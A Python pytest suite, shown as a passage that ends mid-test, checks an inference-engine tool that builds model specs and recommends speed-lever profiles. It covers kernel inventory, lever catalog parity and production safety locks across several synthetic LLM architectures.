#!/usr/bin/env python3
# SPDX-License-Identifier: Apache-2.0
"""Offline CPU-only unit test suite for `tools/banz_forge.py` auto-lever builder & `SPEED_LEVERS.md`.

Run with R47 temporary dirs (never `/tmp` or `%TEMP%`):
  Windows:
    python -m pytest tools/test_banz_forge_auto_levers.py \
      --basetemp="C:/AI Test/Gemini Test/Temporary/w7_forge_test" \
      -o cache_dir="C:/AI Test/Gemini Test/Temporary/w7_forge_cache" -v
  Gaudi (NUMA 1 CPU-only, zero /dev/accel*):
    taskset -c 64-67 python3 -m pytest tools/test_banz_forge_auto_levers.py \
      --basetemp="/mnt/data2/Deletable Test/gemini/w7_forge_test" \
      -o cache_dir="/mnt/data2/Deletable Test/gemini/w7_forge_cache" -v
"""

from __future__ import annotations

import ast
import copy
import json
import os
import re
import shutil
import subprocess
import sys
from pathlib import Path
from typing import Any, Dict, List, Tuple

import pytest

REPO_ROOT = Path(__file__).resolve().parent.parent
TOOLS_DIR = REPO_ROOT / "tools"
MODELS_DIR = REPO_ROOT / "models"
KERNELS_DIR = REPO_ROOT / "kernels" / "src"
SCHEMA_PATH = MODELS_DIR / "schema.json"
SPEED_LEVERS_MD = REPO_ROOT / "SPEED_LEVERS.md"
FORGE_PY = TOOLS_DIR / "banz_forge.py"
CPP_LEVERS = REPO_ROOT / "engine" / "src" / "speed_levers.cpp"
RS_LEVERS = REPO_ROOT / "server" / "src" / "speed_levers.rs"

if str(TOOLS_DIR) not in sys.path:
    sys.path.insert(0, str(TOOLS_DIR))

import banz_forge as bf  # noqa: E402
from shipped_models import SHIPPED_MODEL_SPECS  # noqa: E402
import check_default_profile as cdp  # noqa: E402
import check_model_parity as cmp  # noqa: E402


def _make_family_specs() -> List[Tuple[str, Dict[str, Any]]]:
    """Build representative ModelSpecs across 8 distinct architectures (incl. unseen Mamba SSM)."""
    cases: List[Tuple[str, Dict[str, Any], Dict[str, Any]]] = [
        (
            "hybrid_kda_mla_dsa_mhc_moe",
            {
                "architectures": ["Glm5NextForConditionalGeneration"],
                "model_type": "glm5_next",
                "quantization_config": {"quant_method": "fp8", "fmt": "e4m3", "weight_block_size": [128, 128]},
                "text_config": {
                    "model_type": "glm5_next_text",
                    "hidden_size": 4096, "num_hidden_layers": 45, "vocab_size": 154880,
                    "max_position_embeddings": 1048576, "rms_norm_eps": 1e-5,
                    "num_attention_heads": 64, "num_key_value_heads": 64, "head_dim": 0,
                    "q_lora_rank": 1536, "kv_lora_rank": 512, "qk_nope_head_dim": 256,
                    "qk_rope_head_dim": 0, "v_head_dim": 256, "mla_use_nope": True,
                    "index_n_heads": 32, "index_head_dim": 128, "index_topk": 2048,
                    "mhc": True, "hc_mult": 4, "hc_sinkhorn_iters": 20, "hc_eps": 1e-6,
                    "linear_attention_type": "kda", "linear_num_value_heads": 32,
                    "linear_value_head_dim": 128, "short_conv_kernel_size": 4,
                    "layer_types": ["linear_attention" if i % 4 != 3 else "full_attention" for i in range(45)],
                    "n_routed_experts": 256, "n_shared_experts": 1, "num_experts_per_tok": 8,
                    "moe_intermediate_size": 1536, "first_k_dense_replace": 3,
                    "num_nextn_predict_layers": 1,
                },
            },
            {"metadata": {"total_size": 210_000_000_000}, "weight_map": {"model.layers.0.self_attn.q_a_proj.weight": "s1.safetensors"}},
        ),
        (
            "mla_dsa_mhc_engram_moe",
            {
                "architectures": ["DeepseekV4ForCausalLM"],
                "model_type": "deepseek_v4",
                "quantization_config": {"quant_method": "fp8", "weight_block_size": [128, 128]},
                "hidden_size": 6144, "num_hidden_layers": 32, "vocab_size": 129280,
                "max_position_embeddings": 1048576, "num_attention_heads": 64, "num_key_value_heads": 64,
                "q_lora_rank": 1536, "kv_lora_rank": 512, "qk_nope_head_dim": 128,
                "qk_rope_head_dim": 64, "v_head_dim": 128,
                "index_n_heads": 32, "index_head_dim": 128, "index_topk": 2048,
                "mhc": True, "hc_mult": 4, "hc_sinkhorn_iters": 20,
                "n_routed_experts": 256, "n_shared_experts": 1, "num_experts_per_tok": 8,
                "moe_intermediate_size": 2048, "first_k_dense_replace": 2,
                "num_nextn_predict_layers": 2,
                "engram_config": {"enabled": True, "layers": [2, 16], "head_dim": 256},
            },
            {"metadata": {"total_size": 320_000_000_000}, "weight_map": {"model.layers.0.self_attn.q_a_proj.weight": "d1.safetensors"}},
        ),
        (
            "hybrid_gdn_sparse_gqa_mhc_ple_moe",
            {
                "architectures": ["Qwen4MoeForConditionalGeneration"],
                "model_type": "qwen4_moe",
                "quantization_config": {
                    "quant_method": "fp8", "weight_block_size": [128, 128],
                    "modules_to_not_convert": ["model.language_model.layers.0.linear_attn.in_proj_qkv"],
                    "modules_to_convert": ["ple.ple_embedding.ngram_embedding"],
                },
                "text_config": {
                    "model_type": "qwen4_moe_text",
                    "hidden_size": 2048, "num_hidden_layers": 40, "vocab_size": 248320,
                    "max_position_embeddings": 1048576, "num_attention_heads": 16, "num_key_value_heads": 2,
                    "head_dim": 256, "attention_output_gate": True,
                    "linear_num_value_heads": 32, "linear_num_key_heads": 16,
                    "linear_key_head_dim": 128, "linear_value_head_dim": 128,
                    "hc_count": 4, "hc_lowrank": 256,
                    "indexer_budget": 2048, "indexer_n_heads": 4, "indexer_n_kv_heads": 1, "indexer_head_dim": 128,
                    "mtp_num_hidden_layers": 1, "ple_layer_ids": [2],
                    "rope_parameters": {"rope_theta": 10000000.0, "partial_rotary_factor": 0.25, "mrope_interleaved": True, "mrope_section": [11, 11, 10]},
                    "layer_types": ["linear_attention" if i % 4 != 3 else "full_attention" for i in range(40)],
                    "num_experts": 256, "num_experts_per_tok": 8, "moe_intermediate_size": 512, "n_shared_experts": 1,
                },
            },
            {
                "metadata": {"total_size": 42_000_000_000},
                "weight_map": {
                    "model.language_model.layers.0.attn_hyper_connection.hc_norm.weight": "q1.safetensors",
                    "model.language_model.layers.1.ple.ple_embedding.ngram_embedding.shard_0.weight": "q2.safetensors",
                },
            },
        ),
        (
            "block_diffusion_gemma_sliding",
            {
                "architectures": ["GemmaBlockDiffusionForMaskedLM"],
                "model_type": "gemma3_block_diffusion",
                "hidden_size": 3840, "num_hidden_layers": 12, "vocab_size": 262144,
                "max_position_embeddings": 131072, "num_attention_heads": 16, "num_key_value_heads": 4,
                "head_dim": 256, "intermediate_size": 15360, "hidden_act": "gelu_pytorch_tanh",
                "sliding_window": 1024, "tie_word_embeddings": True,
                "block_diffusion_config": {"block_size": 32, "mask_token_id": 262143, "confidence_threshold": 0.90},
            },
            {"metadata": {"total_size": 24_000_000_000}, "weight_map": {"model.layers.0.self_attn.q_proj.weight": "g1.safetensors"}},
        ),
        (
            "sparse_gqa_block_max_pool_moe",
            {
                "architectures": ["MiniMaxM3SparseForConditionalGeneration"],
                "model_type": "minimax_m3_vl",
                "quantization_config": {"quant_method": "compressed-tensors", "fp8_dtype_flavor": "float8_e4m3fnuz"},
                "text_config": {
                    "hidden_size": 6144, "num_hidden_layers": 24, "vocab_size": 200064,
                    "max_position_embeddings": 1048576, "num_attention_heads": 64, "num_key_value_heads": 4,
                    "head_dim": 128, "use_gemma_norm": True, "use_qk_norm": True, "qk_norm_type": "per_head",
                    "hidden_act": "swigluoai", "dense_intermediate_size": 12288, "intermediate_size": 3072,
                    "num_local_experts": 128, "num_experts_per_tok": 4, "n_shared_experts": 1,
                    "moe_layer_freq": [0, 0] + [1] * 22, "num_mtp_modules": 3,
                    "sparse_attention_config": {
                        "use_sparse_attention": True, "sparse_index_dim": 128, "sparse_num_index_heads": 4,
                        "sparse_topk_blocks": 16, "sparse_block_size": 128,
                        "sparse_attention_freq": [0, 0] + [1] * 22,
                    },
                },
            },
            {"metadata": {"total_size": 180_000_000_000}, "weight_map": {"language_model.model.layers.0.mlp.up_proj.weight": "m1.safetensors"}},
        ),
        (
            "dense_gqa_rope_ar",
            {
                "architectures": ["LlamaForCausalLM"],
                "model_type": "llama",
                "hidden_size": 4096, "num_hidden_layers": 32, "vocab_size": 128256,
                "max_position_embeddings": 131072, "num_attention_heads": 32, "num_key_value_heads": 8,
                "intermediate_size": 14336, "rms_norm_eps": 1e-5, "rope_theta": 500000.0,
            },
            {"metadata": {"total_size": 16_000_000_000}, "weight_map": {"model.layers.0.self_attn.q_proj.weight": "l1.safetensors"}},
        ),
        (
            "sliding_gqa_moe_mtp",
            {
                "architectures": ["MiMoV2FlashForCausalLM"],
                "model_type": "mimo_v2_flash",
                "hidden_size": 4096, "num_hidden_layers": 24, "vocab_size": 151936,
                "max_position_embeddings": 262144, "num_attention_heads": 64, "num_key_value_heads": 8,
                "head_dim": 128, "sliding_window": 128, "n_routed_experts": 128, "num_experts_per_tok": 8,
                "moe_intermediate_size": 2048, "dense_intermediate_size": 16384, "first_k_dense_replace": 1,
                "num_mtp_modules": 4, "quantization_config": {"quant_method": "fp8"},
            },
            {"metadata": {"total_size": 120_000_000_000}, "weight_map": {"model.layers.0.self_attn.q_proj.weight": "mi1.safetensors"}},
        ),
    ]
    out: List[Tuple[str, Dict[str, Any]]] = []
    for name, cfg, widx in cases:
        spec, _ = bf.build_model_spec(f"/synthetic/{name}", cfg, widx)
        out.append((name, spec))

    # 8th family: unseen brand-new Mamba SSM + GQA + MoE architecture constructed as ModelSpec
    mamba_spec = copy.deepcopy(out[-1][1])
    mamba_spec["model_id"] = "unseen-mamba-ssm-48b"
    mamba_spec["family"] = "hybrid_mamba_gqa_moe"
    mamba_spec["hf_reference"]["model_type"] = "nemotron_mamba_h"
    mamba_spec["dimensions"]["recurrent"] = {
        "enabled": True,
        "kind": "Mamba",
        "num_heads": 64,
        "head_dim": 64,
        "short_conv_kernel_size": 4,
        "state_dtype": "FP32",
    }
    mamba_spec["primitives"]["token_mixer"] = ["Recurrent(Mamba)", "Attention(Causal)"]
    mamba_spec["layer_schedule"]["recurrent_layers"] = [i for i in range(24) if i % 4 != 3]
    mamba_spec["layer_schedule"]["attention_layers"] = [i for i in range(24) if i % 4 == 3]
    mamba_rec = bf.recommend_lever_profile(mamba_spec, tp=4)
    mamba_spec["levers"] = dict(mamba_rec["levers"])
    mamba_spec["runner_levers"] = dict(mamba_rec["runner_levers"])
    out.append(("unseen_hybrid_mamba_gqa_moe", mamba_spec))
    return out


def _parse_rs_lever_names(rs_path: Path) -> List[str]:
    text = rs_path.read_text(encoding="utf-8")
    names = re.findall(
        r'LeverDescriptor\s*\{\s*id:\s*LeverId::[A-Za-z0-9_]+,\s*name:\s*"([a-z0-9_]+)"',
        text,
    )
    assert names, "Could not locate LeverDescriptor entries in server/src/speed_levers.rs"
    return names


def test_75_elf_inventory_and_empty_pending() -> None:
    assert bf.PENDING_KERNEL_PREREQS == {}, "Both gdn_recurrent.c and sigmoid_mul_bf16.c exist on disk"
    inv = bf.get_75_elf_inventory(KERNELS_DIR)
    # A new kernel source must be cataloged (op, NO-GO companion or runner variant): name it before any count.
    assert inv["unaccounted_c_files"] == [], f"Uncataloged kernels in kernels/src: {inv['unaccounted_c_files']}"
    has_lightning = (KERNELS_DIR / "banz_lightning_attn_bf16.c").is_file()
    missing_opt_vars = max(0, len(bf.RUNNER_VARIANT_KERNELS) - int(inv["runner_variant_on_disk_count"]))
    expected_total = bf.ELF_CATALOG_TOTAL - int(not has_lightning) - missing_opt_vars
    expected_mapped = expected_total - len(bf.NOGO_COMPANION_KERNELS) - int(inv["runner_variant_on_disk_count"])
    expected_missing = ["mamba_ssd_recurrent.c"] if has_lightning else ["banz_lightning_attn_bf16.c", "mamba_ssd_recurrent.c"]
    assert inv["expected_elf_total"] == bf.ELF_CATALOG_TOTAL
    assert inv["c_source_count"] == expected_total
    assert inv["h_header_count"] == 3
    assert inv["mapped_on_disk_count"] == expected_mapped
    assert inv["nogo_companion_on_disk_count"] == len(bf.NOGO_COMPANION_KERNELS)
    assert inv["runner_variant_on_disk_count"] >= 2
    assert (inv["mapped_on_disk_count"] + inv["nogo_companion_on_disk_count"]
            + inv["runner_variant_on_disk_count"]) == expected_total
    assert inv["mapped_not_on_disk"] == expected_missing
    mapped_kernel_files = {kf for kf, _ in bf.OP_TO_KERNEL.values()}
    for variant, (parent, _) in bf.RUNNER_VARIANT_KERNELS.items():
        assert parent in mapped_kernel_files, f"runner variant {variant} names an unmapped parent {parent}"
        assert variant not in mapped_kernel_files and variant not in bf.NOGO_COMPANION_KERNELS

    glm_spec = json.loads((MODELS_DIR / "glm53_flash.json").read_text(encoding="utf-8"))
    q4_spec = json.loads((MODELS_DIR / "qwen4_35b_a3b.json").read_text(encoding="utf-8"))
    assert "mhc_sink_norm_f8" in bf.required_ops_for_spec(glm_spec)
    assert "mhc_sink_norm_f8" not in bf.required_ops_for_spec(q4_spec)
    assert "hc_pre_mix_t8" in bf.required_ops_for_spec(q4_spec)
    assert "df2_topk_merge_sel" in bf.required_ops_for_spec(q4_spec)

    must_have_files = {
        "banz_df2_draft_fused_bf16.c",
        "banz_wy_prefill_ops_hilo_bf16.c",
        "banz_prmoe_f8mac_gu_swiglu_fp8.c",
        "banz_mme_prefill_flash_bf16.c",
        "banz_mme_dsa_softmax_bf16.c",
        "banz_roce_reduce_bf16.c",
        "banz_fp32_sum4_ordered.c",
        "banz_int4_kv_quant_idx_bf16.c",
        "banz_int4_kv_dequant_idx_bf16.c",
        "banz_qwen4_gdn_mega_bf16.c",
        "banz_prmoe_f8mac_fast.c",
        "banz_decode_slim_kda_bf16.c",
        "banz_glm53_kda_mega_bf16.c",
        "banz_qwen4_gdn_mega_24tpc_bf16.c",
        "banz_moe_router_topk_fast_bf16.c",
        "banz_qwen4_hc_silu_f8_bf16.c",
        "banz_qwen4_mega_post_f8_bf16.c",
        "banz_decode_slim_swiglu_f8.c",
        "banz_decode_slim_splitkv_bf16.c",
        "gdn_recurrent.c",
        "sigmoid_mul_bf16.c",
        "banz_dsv4_swiglu_q32_bf16.c",
        "banz_dsv4_hc_norm_q32_bf16.c",
        "banz_dsv4_router_f32.c",
        "banz_dsv4_engram_gate_bf16.c",
        "banz_dsv4_moe_combine_f32.c",
        "banz_dsv4_argmax_part_f32.c",
        "banz_dsv4_hc_mixes_f32.c",
        "banz_dsv4_moe_slots_f32.c",
        "banz_dsv4_fp8b32_expand_bf16.c",
        "banz_dsv4_moe_dispatch_i32.c",
        "banz_dsv4_fp4_rgemv_bf16.c",
        "banz_dsv4_fp4b32_expand_bf16.c",
        "banz_dsv4_fp4_fake_quant_bf16.c",
        "banz_dsv41_csa_pool_f32.c",
        "banz_dsv41_kv_write_bf16.c",
    }
    mapped_files = {kf for kf, _ in bf.OP_TO_KERNEL.values()}
    assert must_have_files.issubset(mapped_files)
    for kf in must_have_files:
        assert (KERNELS_DIR / kf).is_file(), f"Missing mapped kernel on disk: {kf}"


def test_decode_kernel_overrides() -> None:
    inventory = bf.get_85_elf_inventory(KERNELS_DIR)
    assert inventory["wave16_unaccounted"] == []
    assert inventory["wave16_missing"] == []
    missing_opt_vars = max(0, len(bf.RUNNER_VARIANT_KERNELS) - int(inventory["runner_variant_on_disk_count"]))
    expected_w23_here = bf.ELF_CATALOG_TOTAL_W23 - missing_opt_vars
    assert bf.ELF_CATALOG_TOTAL_W23 == bf.ELF_CATALOG_TOTAL + len(bf.WAVE16_TPC_KERNELS)
    assert inventory["total_c_source_count"] == expected_w23_here
    for model, scope, ops in (
        ("glm53_flash", "tp4_runner_levers", {"kda_mega"}),
        ("qwen4_35b_a3b", "tp1_runner_levers",
         {"gdn_mega_24tpc", "router_topk_fast", "hc_silu_f8", "mega_post_f8"}),
    ):
        spec = json.loads((MODELS_DIR / (model + ".json")).read_text(encoding="utf-8"))
        spec[scope] = dict.fromkeys(ops, False)
        assert ops.isdisjoint(bf.required_ops_for_spec(spec))
        spec[scope] = dict.fromkeys(ops, True)
        assert ops.issubset(bf.required_ops_for_spec(spec))


def test_p7_mme_buckets_and_plan() -> None:
    p7 = bf.MME_BATCH_ROWS_P7
    assert len(p7) == 34
    assert list(p7) == sorted(set(p7))
    assert p7[0] == 1 and p7[-1] == 4096
    assert set(bf.MME_BATCH_ROWS).issubset(set(p7))
    assert set(bf.MME_BATCH_ROWS_EXACT_18).issubset(set(p7))
    # Full B=1..16 x K=8 speculative verify coverage
    for b in range(1, 17):
        if b * 8 in (8, 16, 24, 32, 40, 48, 56, 64, 80, 96, 112, 128):
            assert b * 8 in p7

    q4 = json.loads((MODELS_DIR / "qwen4_35b_a3b.json").read_text(encoding="utf-8"))
    plan = bf.build_mme_plan(q4, [1], p7_buckets=True)
    assert plan["bucket_profile"] == "p7"
    assert plan["m_buckets"] == list(p7)
    assert plan["unique_shape_count"] > 0
    assert all(s["trans_a"] == 0 and s["trans_b"] == 1 for s in plan["shapes"])
    assert any(s["m"] == 4096 for s in plan["shapes"])


def test_canonical_levers_strict_production_all_families() -> None:
    catalog = cmp.parse_speed_lever_catalog(CPP_LEVERS)
    assert len(catalog) == 78
    by_name = {c["name"]: c for c in catalog}

    exp_names = {c["name"] for c in catalog if c.get("safety") == "experimental"}
    hw_names = {c["name"] for c in catalog if c.get("safety") == "hw_fault_gated"}
    assert len(exp_names) == 12
    assert hw_names == {"b2b_no_fence", "dynamic_edma_wd_ctxt", "qwen4_swz_f8"}

    rs_names = _parse_rs_lever_names(RS_LEVERS)
    assert set(rs_names) == set(by_name.keys()) and len(rs_names) == 78

    for fam_name, spec in _make_family_specs():
        errs = bf.validate_spec_against_schema(spec, SCHEMA_PATH)
        assert errs == [], f"{fam_name} schema errors: {errs}"

        for tp in (1, 2, 4, 8):
            plan = bf.recommend_lever_profile(spec, tp=tp, kernels_dir=KERNELS_DIR)
            lv = plan["levers"]
            # Zero unknown keys outside the 78 canonical registry
            unknown = set(lv.keys()) - set(by_name.keys())
            assert unknown == set(), f"{fam_name} TP{tp} unknown canonical keys: {unknown}"

            # Zero experimental levers enabled (strict_production() safety)
            for ek in exp_names:
                if ek in lv:
                    val = lv[ek]
                    assert val in (False, "off"), f"{fam_name} TP{tp} enabled experimental lever {ek}={val!r}"

            # Hardware-fault-gated levers strictly False
            assert lv["dynamic_edma_wd_ctxt"] is False
            assert lv["b2b_no_fence"] is False

            # Non-negotiable permanent policy locks + consistent lm_head_fp8_143 resolution
            assert lv["enforce_4bit_kv_policy"] is True
            assert lv["kv_mode"] == "int4"
            assert lv["qo_side_fwht"] is True
            assert lv["dense_fp8_143"] is True
            assert lv["lm_head_fp8_143"] is plan["lm_head_fp8_143"]
            if "lm_head_fp8" in bf._accepted_levers_for_runner(plan["runner_binary_hint"]):
                assert plan["runner_levers"]["lm_head_fp8"] is plan["lm_head_fp8_143"]
            else:  # the spec runner takes only canonical keys, so the runner alias is filtered out
                assert "lm_head_fp8" not in plan["runner_levers"]
            assert lv["sub4_weight_unpack"] == "off"
            assert lv["fp6_weight_unpack"] == "off"
            assert lv["preserve_thinking"] is True
            assert lv["reasoning_effort"] == "high"
            assert lv["static_qman_5edma"] is False
            assert lv["tpc_two_boxes"] is False
            assert lv["fused_hc_pre_mix"] is False
            assert lv["prmoe_grp8_decode"] is False


def test_pure_architecture_rename_invariance() -> None:
    """Changing model_id, family, model_type, and architectures MUST NOT alter any lever decision."""
    specs = dict(_make_family_specs())
    for key in (
        "hybrid_kda_mla_dsa_mhc_moe",
        "hybrid_gdn_sparse_gqa_mhc_ple_moe",
        "dense_gqa_rope_ar",
        "unseen_hybrid_mamba_gqa_moe",
    ):
        base = specs[key]
        for alias_id, alias_mt in (
            ("glm53-flash", "glm5_next_text"),
            ("qwen4-35b-a3b", "qwen4_moe_text"),
            ("acme-nova-999b-v3", "totally_unknown_arch_2027"),
        ):
            mut = copy.deepcopy(base)
            mut["model_id"] = alias_id
            mut["family"] = "completely_unrelated_family_name"
            mut["hf_reference"]["model_type"] = alias_mt
            mut["hf_reference"]["architectures"] = ["MysteryForCausalLM"]

            for tp in (1, 4):
                p_base = bf.recommend_lever_profile(base, tp=tp, kernels_dir=KERNELS_DIR)
                p_mut = bf.recommend_lever_profile(mut, tp=tp, kernels_dir=KERNELS_DIR)
                for field in (
                    "levers",
                    "tp1_runner_levers",
                    "tp4_runner_levers",
                    "runner_levers",
                    "policy_locks",
                    "nogo_locks",
                    "env_locks",
                    "kernel_map",
                    "requires_allow_experimental",
                    "runner_binary_hint",
                ):
                    assert p_base[field] == p_mut[field], (
                        f"Rename invariance violated on {key} TP{tp} field={field} alias={alias_id}"
                    )


def test_hybrid_kda_mla_dsa_tp4_champion_parity() -> None:
    specs = dict(_make_family_specs())
    plan = bf.recommend_lever_profile(specs["hybrid_kda_mla_dsa_mhc_moe"], tp=4, kernels_dir=KERNELS_DIR)
    rlv = plan["tp4_runner_levers"]
    lv = plan["levers"]

    assert plan["requires_allow_experimental"] is False
    assert plan["enabled_experimental_levers"] == []
    assert lv["drafter_mode"] == "dflash2"
    assert lv["adaptive_spec_depth"] is False
    assert lv["kda_prefill_causal"] is False
    assert lv["prmoe_f8mac"] is True
    assert lv["qwen4_swz_f8"] is False
    assert lv["splitkv_int4_inline"] is False
    assert lv["batched_dsa_indexer_mme"] is True
    assert lv["hugepages_dma"] is True

    expected_rlv = {
        "prepared_chain": True,
        "enable_epoch_snapshot": True,
        "cross_layer_mme_tpc_overlap": True,
        "batch_mla_absorb": True,
        "batch16_qabs_oabs_mme": True,
        "system_prefix_checkpoint": True,
        "df2_draft_fused_kernel": True,
        "fused_mla_tr": True,
        "fused_kvq_scatter": True,
        "mla_attn_box1": True,
        "sram_hot_act": True,
        "fwht_kv": True,
        "dsa_dbl_buf": True,
        "dsa_cache_macro": True,
        "dsa_mme_prefill": True,
        "dsa_mme_skip_empty": False,
        "kda_prefill_causal": False,
        "kda_vlm_fast": True,
        "fused_kda_onorm": True,
        "wy_chunk_size": 16,
        "kda_slim_split_v2": False,
        "kda_wy_hilo_fp32": False,
        "kda_wy_shared_tmpl": False,
        "kda_wy_f32_io": False,
        "mhc_sink_norm_f8": False,
        "prmoe_f8mac": True,
        "prmoe_gu_swiglu_fp8": True,
        "prmoe_f8mac_grp": False,
        "prmoe_reg2_t8": False,
        "device_route_sort": False,
        "glm_down_24box_verify": True,
        "fused_mhc_post_ms": True,
        "direct_scaleup_nic": True,
        "det_roce_ar": True,
        "roce_min_bytes": 65536,
        "pchain_v2_dag": True,
        "overlap_ar_dequant": True,
        "split_half_ar": True,
        "prefill_interleave_slice": 512,
        "sampled_spec_verify": True,
        "adaptive_spec_depth": False,
        "clear_thinking": False,
        "mme_moe_scale_mode": "sram_bf16",
    }
    for k, v in expected_rlv.items():
        assert rlv[k] == v, f"TP4 MLA+KDA runner lever {k}: expected {v!r}, got {rlv.get(k)!r}"
    assert plan["mme_plan_hint"].endswith("_mme_tp4_p7.bzf1")
    assert "B=16 q_abs/o_abs" in plan["mme_p7_notes"]


def test_hybrid_gdn_sparse_gqa_tp1_champion_parity() -> None:
    specs = dict(_make_family_specs())
    plan = bf.recommend_lever_profile(specs["hybrid_gdn_sparse_gqa_mhc_ple_moe"], tp=1, kernels_dir=KERNELS_DIR)
    rlv = plan["tp1_runner_levers"]
    lv = plan["levers"]

    assert plan["requires_allow_experimental"] is False
    assert plan["runner_accepts_allow_experimental_flag"] is True
    assert plan["enabled_experimental_levers"] == []
    assert lv["drafter_mode"] == "dflash2"
    assert lv["lm_head_fp8_143"] is True
    assert lv["adaptive_spec_depth"] is True
    assert lv["gdn_diag_inv16"] is True
    assert lv["prmoe_f8mac"] is False
    assert lv["qwen4_swz_f8"] is False
    assert lv["splitkv_int4_inline"] is True
    assert lv["mme_longctx_attn"] is True
    assert lv["dflash2_early_tap_overlap"] is True
    assert lv["ple_host_pdma_overlap"] is True

    expected_rlv = {
        "prepared_chain": True,
        "enable_epoch_snapshot": True,
        "prefix_prefill_skip": True,
        "system_prefix_checkpoint": True,
        "prefill_fused_ops": False,
        "prefill_pool_trim": False,
        "cascade_prefix_attn": False,
        "lm_head_fp8": True,
        "mme_prefill_flash_attn": True,
        "mme_prefill_flash_fp8": False,
        "mme_prefill_flash_sm1p": False,
        "mme_prefill_flash_resident": True,
        "prefill_fa_bf16_shadow": True,
        "prefill_chunk": 0,
        "prefill_chunk_2048": True,
        "incr_kv_deq": True,
        "kv_quant_idx": True,
        "kv_deq_idx": True,
        "c5_shared_m64_verify": True,
        "c5_causal_ver_suf": True,
        "c5_tok_major_vec_sc": True,
        "c5_fast_f8_interior": False,
        "pchain_dep_waits": True,
        "fused_qsa_norm_rope": True,
        "fused_gdn_norm_sig": True,
        "fused_hc_post_norm": True,
        "fused_hc_pre_mix": False,
        "fused_moe_epilogue": True,
        "hc_pre_mix_t8": False,
        "wy_prefill": True,
        "wy_chunk_size": 64,
        "wy_min_t": 64,
        "gdn_slim_split_v2": True,
        "qwen4_gdn_mega": True,
        "qwen4_gdn_mega_v8": False,
        "qwen4_gdn_mega_v8_v2": False,
        "prmoe_f8mac": True,
        "prmoe_gu_swiglu_fp8": True,
        "fused_swiglu_f8": True,
        "swz_f8": False,
        "prmoe_f8mac_grp": False,
        "prmoe_f8mac_reg2_t8": False,
        "prmoe_f8mac_dedup_t8": False,
        "df2_fast_draft": True,
        "df2_draft_fused_kernel": True,
        "df2_early_ov_fused": True,
        "df2_draft_fused_norm": False,
        "df2_topk_merge_oncard": False,
        "spec_sampled_verify": True,
        "adaptive_spec_depth": True,
        "ple_overlap": True,
        "moe_scale_mode": "sram_bf16",
    }
    for k, v in expected_rlv.items():
        assert rlv[k] == v, f"TP1 GDN+SparseGQA runner lever {k}: expected {v!r}, got {rlv.get(k)!r}"


def test_dense_diffusion_mtp_and_unseen_mamba_families() -> None:
    specs = dict(_make_family_specs())

    # Dense autoregressive GQA
    p_dense = bf.recommend_lever_profile(specs["dense_gqa_rope_ar"], tp=1, kernels_dir=KERNELS_DIR)
    assert p_dense["levers"]["drafter_mode"] == "off"
    assert p_dense["levers"]["prmoe_fp8_act"] is False
    assert p_dense["levers"]["mme_grouped_moe_prefill"] is False
    assert p_dense["levers"]["prompt_lookup_spec"] is True
    # h_kv=8 != 2: off on a dedicated runner, filtered out on the spec runner
    assert p_dense["tp1_runner_levers"].get("c5_tok_major_vec_sc", False) is False
    assert p_dense["kernel_gap_summary"]["missing_count"] == 0

    # Block-Diffusion Gemma
    p_diff = bf.recommend_lever_profile(specs["block_diffusion_gemma_sliding"], tp=1, kernels_dir=KERNELS_DIR)
    assert p_diff["levers"]["drafter_mode"] == "off"
    assert p_diff["levers"]["prompt_lookup_spec"] is False
    assert p_diff["kernel_map"]["diffusion_unmask"] == "diffusion_unmask_step.c"
    assert p_diff["kernel_gap_summary"]["missing_count"] == 0

    # Sliding GQA + MoE + native MTP (no DFlash2)
    p_mtp_tp2 = bf.recommend_lever_profile(specs["sliding_gqa_moe_mtp"], tp=2, kernels_dir=KERNELS_DIR)
    p_mtp_tp4 = bf.recommend_lever_profile(specs["sliding_gqa_moe_mtp"], tp=4, kernels_dir=KERNELS_DIR)
    assert p_mtp_tp2["levers"]["drafter_mode"] == "mtp"
    assert p_mtp_tp2["levers"]["adaptive_spec_depth"] is True
    assert p_mtp_tp4["levers"]["adaptive_spec_depth"] is False
    if "mtp_draft_k" in bf._accepted_levers_for_runner(p_mtp_tp4["runner_binary_hint"]):
        assert p_mtp_tp4["tp4_runner_levers"]["mtp_draft_k"] == 2
    else:  # the spec runner reads the draft depth from the spec, not a runner key
        assert "mtp_draft_k" not in p_mtp_tp4["tp4_runner_levers"]
    assert p_mtp_tp4["kernel_gap_summary"]["missing_count"] == 0

    # Unseen Mamba SSM + GQA + MoE (targets banz_qwen4_tp_runner -> GLM-only `fast_conv_commit` filtered out!)
    p_mamba = bf.recommend_lever_profile(specs["unseen_hybrid_mamba_gqa_moe"], tp=4, kernels_dir=KERNELS_DIR)
    assert p_mamba["arch_traits"]["recurrent_kind"] == "MAMBA"
    assert p_mamba["tp4_runner_levers"].get("wy_prefill", False) is False  # off, or filtered on the spec runner
    assert "fast_conv_commit" not in p_mamba["tp4_runner_levers"]
    assert p_mamba["kernel_map"]["recurrent_mamba"] == "mamba_ssd_recurrent.c"
    assert p_mamba["kernel_gap_summary"]["missing_count"] == 1
    assert p_mamba["kernel_gap_summary"]["ready_for_day1"] is False


def test_all_proven_nogo_levers_explicitly_locked_off() -> None:
    required_nogos = {
        "dynamic_edma_wd_ctxt",
        "static_qman_5edma",
        "df2_draft_fused_norm",
        "prmoe_f8mac_grp",
        "prmoe_grp8_decode",
        "prmoe_f8mac_reg2_t8",
        "prmoe_f8mac_dedup_t8",
        "prmoe_reg2_t8",
        "kda_slim_split_v2",
        "c5_fast_f8_interior",
        "mme_attn_fast_f8",
        "mme_prefill_flash_sm1p",
        "fused_hc_pre_mix",
        "qwen4_gdn_mega_v8",
        "qwen4_gdn_mega_v8_v2",
        "BANZ_GLM53_DEVICE_SAMPLER",
        "dsa_mme_skip_empty",
        "kda_wy_shared_tmpl",
        "kda_wy_hilo_fp32",
        "swz_f8",
        "mme_prefill_flash_fp8",
        "sub4_weight_unpack",
        "fp6_weight_unpack",
        "mhc_sink_norm_f8",
        "kda_wy_f32_io",
        "hc_pre_mix_t8",
        "df2_topk_merge_oncard",
        "prefill_fused_ops",
        "prefill_pool_trim",
        "ar_deq_overlap",
        "roce_skip_redundant_votes",
        "moe_verify_pin_tpc",
        "qwen4_swz_f8",
        "topk64_fast",
        "sram_resident_gdn_state",
        "horiz_gemm_fusion",
    }
    assert required_nogos == set(bf.PROVEN_NOGO_LEVERS.keys())
    assert len(bf.PROVEN_NOGO_LEVERS) == 36
    assert "system_prefix_checkpoint" not in bf.RUNNER_SCOPED_NOGO_LEVERS
    assert "pchain_dep_waits" in bf.RUNNER_SCOPED_NOGO_LEVERS
    for k, meta in bf.PROVEN_NOGO_LEVERS.items():
